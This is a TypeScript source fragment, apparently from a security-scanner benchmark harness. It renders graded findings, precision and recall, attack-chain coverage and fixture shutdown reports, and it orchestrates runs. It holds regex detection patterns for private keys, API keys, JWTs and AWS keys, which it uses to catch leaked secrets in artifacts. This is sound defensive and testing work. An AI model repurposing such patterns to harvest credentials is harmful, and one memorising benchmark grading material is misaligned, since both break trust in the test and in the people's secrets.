      ? `- ranked probe plan: Tier A ${mono.probePlan.priority}; schema-typed ${mono.probePlan.schemaTyped}; subset ${mono.probePlan.probeSubset}/${mono.probePlan.totalRoutes} across ${mono.probePlan.clusters} clusters`
      : '- ranked probe plan: not measured')
    lines.push(`- 4-hop confirmations: ${mono.fourHopConfirmations}/3`)
    lines.push('')
    lines.push('### Per-slice funnel (Tier-A 4-hop)')
    lines.push('')
    lines.push(...renderSliceFunnelMarkdown(mono.sliceFunnel ?? []))
  }
  if (result.grade) {
    lines.push('')
    lines.push('## Grading')
    lines.push('')
    lines.push(`submitted=${result.grade.submitted} tp=${result.grade.truePositives} fp=${result.grade.falsePositives} precision=${pct(result.grade.submitted ? result.grade.precision : null)} recall=${pct(result.grade.recall)}`)
    if (result.grade.claims.length) {
      lines.push('')
      lines.push('| claim | endpoint | matched | reason |')
      lines.push('| --- | --- | --- | --- |')
      for (const claim of result.grade.claims) {
        lines.push(`| ${claim.kind} | \`${claim.finding.method ?? 'ANY'} ${claim.finding.endpoint}\` | ${claim.matched?.id ?? '—'} | ${claim.reason} |`)
      }
    }
    if (result.grade.missed.length) {
      lines.push('')
      lines.push('Missed truth findings:')
      for (const missed of result.grade.missed) lines.push(`- \`${missed.id}\` ${missed.method ?? 'ANY'} ${missed.endpoint}`)
    }
    if (chains.length) {
      lines.push('')
      lines.push('Chains:')
      for (const chain of chains) lines.push(`- \`${chain.id}\`: ${chain.covered}/${chain.total}${chain.complete ? ' complete' : ''}`)
    }
  }
  lines.push('')
  lines.push('## Shutdown / orphans')
  lines.push('')
  lines.push(`- engine tasks remaining: ${result.meta.shutdown.engineBusy}`)
  lines.push(`- fixture stopped cleanly: ${result.meta.shutdown.fixtureStopped}`)
  lines.push(`- canary stopped cleanly: ${result.meta.shutdown.canaryStopped}`)
  lines.push(`- staging orphans after cleanup: ${result.meta.shutdown.stagingOrphansAfterCleanup.length}`)
  lines.push(`- worker containers remaining: ${result.meta.shutdown.workspaceContainers ?? 'not probed'}`)
  lines.push('')
  lines.push('## Notes')
  lines.push('')
  for (const note of result.meta.notes) lines.push(`- ${note}`)
  return lines.join('\n')
}

function renderSummaryMarkdown(summary: RealismSummary): string {
  const lines: string[] = []
  lines.push('# Realism exit gates')
  lines.push('')
  lines.push(`- mode: \`${summary.mode}\`${summary.noLlm ? ' (`--no-llm`)' : ' (agentic)'}`)
  lines.push(`- git: \`${summary.gitSha}\`; generated: ${new Date(summary.generatedAt).toISOString()}`)
  lines.push(`- fixtures: ${summary.passed} gate pass / ${summary.failed} not passing`)
  lines.push(`- artifact secret scan: ${summary.secretScan.clean ? 'clean' : 'FAILED'}`)
  lines.push('')
  lines.push('| fixture | wiring | capability | overall | stage | TP | FP | precision | recall | chains | oob_wiring_fnr | capability_recall |')
  lines.push('| --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- |')
  for (const cell of summary.cells) {
    const grade = cell.metrics.grade
    const chains = grade ? grade.chains.filter(chain => chain.complete).length : 0
    const chainTotal = grade?.chains.length ?? 0
    const oob = cell.metrics.oob
    const fnr = oob?.wiringFnr?.rate ?? null
    const fnrCell = oob?.wiringFnr
      ? `${pct(fnr)} ${fnr === null ? 'UNMEASURED' : (fnr <= 0.05 ? 'PASS' : 'FAIL')}`
      : 'n/a'
    const recallCell = oob?.capability
      ? `${pct(oob.capability.recall)} (${oob.capability.confirmed}/${oob.capability.planted}) ${(oob.capability.recall ?? 0) >= 0.75 ? 'PASS' : 'FAIL'}`
      : 'n/a'
    lines.push(`| ${cell.fixture} | ${cell.wiringPassed ? 'PASS' : 'FAIL'} | ${cell.capabilityPassed ? 'PASS' : 'FAIL'} | ${cell.passed ? 'PASS' : 'FAIL'} | \`${cell.failureStage}\` | ${grade?.truePositives ?? 'n/a'} | ${grade?.falsePositives ?? 'n/a'} | ${pct(grade && grade.submitted ? grade.precision : null)} | ${pct(grade?.recall)} | ${chains}/${chainTotal} | ${fnrCell} | ${recallCell} |`)
  }
  lines.push('')
  for (const cell of summary.cells) {
    lines.push(`## ${cell.fixture}`)
    lines.push('')
    lines.push(`Failure stage: \`${cell.failureStage}\` — ${cell.failureDetail}`)
    lines.push('')
    lines.push(`Wiring: **${cell.metrics.wiring.status.toUpperCase()}**; capability: **${cell.capabilityPassed ? 'PASS' : 'FAIL'}**`)
    lines.push('')
    for (const criterion of cell.metrics.criteria) {
      lines.push(`- [${criterion.met ? 'x' : ' '}] ${criterion.label}: ${criterion.observed}`)
    }
    lines.push('')
  }
  return lines.join('\n')
}

// ---------------------------------------------------------------------------------------------
// Artifact secret / salt scanning
// ---------------------------------------------------------------------------------------------

const GENERIC_SECRET_PATTERNS: Array<{ kind: string; pattern: RegExp }> = [
  { kind: 'private_key', pattern: /-----BEGIN [A-Z ]*PRIVATE KEY-----/ },
  { kind: 'provider_key', pattern: /\bsk-[A-Za-z0-9_-]{20,}/ },
  { kind: 'jwt', pattern: /\beyJ[A-Za-z0-9_-]{16,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}/ },
  { kind: 'aws_key', pattern: /\bAKIA[0-9A-Z]{16}\b/ },
]

export function scanArtifacts(input: {
  files: string[]
  secrets: readonly NamedSecret[]
  salt?: string
}): SecretScanResult {
  const matches: Array<{ file: string; kind: string }> = []
  const scanned: string[] = []
  for (const file of input.files) {
    let text = ''
    try { text = readFileSync(file, 'utf8') } catch { continue }
    scanned.push(file)
    const kinds = new Set<string>()
    for (const secret of input.secrets) {
      if (secret.value.length >= 8 && text.includes(secret.value)) kinds.add('known_secret')
    }
    if (input.salt && input.salt.length >= 8 && text.includes(input.salt)) kinds.add('heldout_salt')
    for (const { kind, pattern } of GENERIC_SECRET_PATTERNS) if (pattern.test(text)) kinds.add(kind)
    for (const kind of kinds) matches.push({ file, kind })
  }
  return { clean: matches.length === 0, files: scanned, matches }
}

// ---------------------------------------------------------------------------------------------
// Orchestration
// ---------------------------------------------------------------------------------------------

function finishProcess(code: number): void {
  process.exitCode = code
  // Flush piped stdout/stderr, then exit deterministically: a RUN can leave browser sockets
  // or library timers alive after a clean engine/fixture teardown, and a benchmark must not
  // hang after its artifacts are written.
  const done = (): void => { process.exit(code) }
  if (process.stdout.writableLength === 0 && process.stderr.writableLength === 0) {
    setTimeout(done, 10)
    return
  }
  process.stdout.write('', () => process.stderr.write('', done))
}

async function main(): Promise<void> {
  const args = parseRealismArgs(process.argv.slice(2))
  if (args.help) {
    process.stdout.write(usage)
    return
  }
  assertLocalLabAllowed()
  mkdirSync(args.outDir, { recursive: true, mode: 0o700 })

  const controller = new AbortController()
  const onSignal = (): void => controller.abort()
  process.once('SIGINT', onSignal)
  process.once('SIGTERM', onSignal)

  const progress = (line: string): void => {
    const stream = args.json || args.md ? process.stderr : process.stdout
    stream.write(line)
  }
  progress(
    `[realism] ${args.fixtures.length} fixture(s): ${args.fixtures.join(', ')} mode=${args.mode}`
    + `${args.noLlm ? ' no-llm' : ' agentic'} budget=$${args.budgetUsd} seed=${args.seed}\n`,
  )

  const cells: RealismCellResult[] = []
  try {
    for (const fixture of args.fixtures) {
      if (controller.signal.aborted) break
      progress(`[realism] starting ${fixture}\n`)
      const result = await runCell(args, fixture, controller.signal, line => progress(`${line}\n`))
      cells.push(result)
      progress(
        `[realism] finished ${fixture}: ${result.passed ? 'PASS' : 'FAIL'} stage=${result.failureStage} `
        + `tp=${result.grade?.truePositives ?? 'n/a'} fp=${result.grade?.falsePositives ?? 'n/a'} `
        + `${result.meta.durationMs}ms\n`,
      )
    }
  } finally {
    process.removeListener('SIGINT', onSignal)
    process.removeListener('SIGTERM', onSignal)
  }

  // Scan every artifact produced by this invocation (including summaries after they are written).
  const baseFiles: string[] = []
  for (const cell of cells) {
    const slug = `${cell.fixture}-${cell.mode}${cell.noLlm ? '-no-llm' : ''}`
    for (const suffix of ['.json', '.md', '.meta.json', '.findings.json']) {
      const file = join(args.outDir, `${slug}${suffix}`)
      if (existsSync(file)) baseFiles.push(file)
    }
  }
  const salt = process.env.KOVO_RB_HELDOUT_SALT
  const summary: RealismSummary = {
    suite: 'kovo-realism-gates',
    generatedAt: Date.now(),
    gitSha: resolveGitSha(),
    mode: args.mode,
    noLlm: args.noLlm,
    cells,
    passed: cells.filter(cell => cell.passed).length,
    failed: cells.filter(cell => !cell.passed).length,
    secretScan: { clean: true, files: [], matches: [] },
  }
  const summaryJson = join(args.outDir, 'summary.json')
  const summaryMd = join(args.outDir, 'summary.md')
  writeFileSync(summaryJson, `${JSON.stringify(summary, null, 2)}\n`, { mode: 0o600 })
  writeFileSync(summaryMd, `${renderSummaryMarkdown(summary)}\n`, { mode: 0o600 })
  const allFiles = [...baseFiles, summaryJson, summaryMd]
  const scan = scanArtifacts({ files: allFiles, secrets: OBSERVED_SECRETS, ...(salt ? { salt } : {}) })
  summary.secretScan = scan
  writeFileSync(summaryJson, `${JSON.stringify(summary, null, 2)}\n`, { mode: 0o600 })

  if (args.json) process.stdout.write(`${JSON.stringify(summary, null, 2)}\n`)
  if (args.md) process.stdout.write(`${renderSummaryMarkdown(summary)}\n`)
  if (!args.json && !args.md) {
    process.stdout.write('\n')
    process.stdout.write(renderSummaryMarkdown(summary))
    process.stdout.write('\n')
  }

  if (!scan.clean) {
    const detail = scan.matches.map(match => `${match.file.split('/').pop()}:${match.kind}`).join(', ')
    process.stderr.write(`error: artifact secret/salt scan failed (${detail})\n`)
    finishProcess(4)
    return
  }
  const errors = cells.filter(cell => cell.error && cell.failureStage !== 'gate_incomplete')
  if (cells.some(cell => cell.failureStage === 'interrupted') || (controller.signal.aborted && cells.length === 0)) {
    finishProcess(130)
    return
  }
  if (errors.length) {
    for (const cell of errors) process.stderr.write(`error: ${cell.fixture}: ${cell.error}\n`)
    finishProcess(1)
    return
  }
  finishProcess(args.failOnGate && cells.some(cell => !cell.passed) ? 3 : 0)
}

const isMain = process.argv[1] ? import.meta.url === pathToFileURL(resolve(process.argv[1])).href : false
if (isMain) {
  registerBenchmarkProviderHooks()
  main().catch(error => {
    process.stderr.write(`error: ${(error as Error).message}\n`)
    finishProcess(Number((error as { exitCode?: number }).exitCode ?? 1))
  })
}
